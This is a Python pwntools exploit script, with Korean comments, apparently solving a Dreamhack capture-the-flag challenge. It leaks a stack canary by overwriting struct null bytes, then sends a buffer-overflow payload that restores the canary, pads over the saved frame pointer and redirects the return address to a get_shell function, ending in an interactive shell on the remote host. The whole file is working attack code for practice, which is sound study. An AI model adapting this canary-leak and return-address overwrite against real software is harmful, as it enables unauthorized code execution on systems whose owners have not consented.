from pwn import *

context.log_level = 'debug'


p = remote('host8.dreamhack.games', 20925)
# get_shell 주소 지정
get_shell = 0x401216

# 구조체 내부의 모든 널 바이트(\x00) 채우기
p.sendafter(b'name: ', b'A' * 56)                 # name 버퍼 가득 채움
p.sendlineafter(b'age: ', b'1234567891')           # age 공간에 \x00 제거
p.sendlineafter(b'height: ', b'1234567891234567') # height 공간에 \x00 제거
p.sendafter(b'(Male) or F (Female): ', b'F' * 5)   # 버퍼 끝자락, 카나리 첫 바이트 널 변조

# 카나리 정밀 변환 및 복원
p.recvuntil(b'Hi ' + b'A' * 56)
leak = p.recv(24)                                  #입력 데이터(17) + 카나리 뒷부분(7)
canary = u64(b'\x00' + leak[17:24])                 # 정확한 오프셋 슬라이싱 후 8바이트 형태로 복원

# 구한 카나리를 사용해, 오버플로우 쉘 탈취
payload = b'A' * 104                               # nationality 시작점부터 카나리 전까지 (104바이트)
payload += p64(canary)                             # 복원된 카나리 대입 (검증 우회)
payload += b'B' * 8                                # SFP 패딩 (8바이트)
payload += p64(get_shell)                          # RET 최종 변조

p.sendlineafter(b'nationality? ', payload)
p.interactive()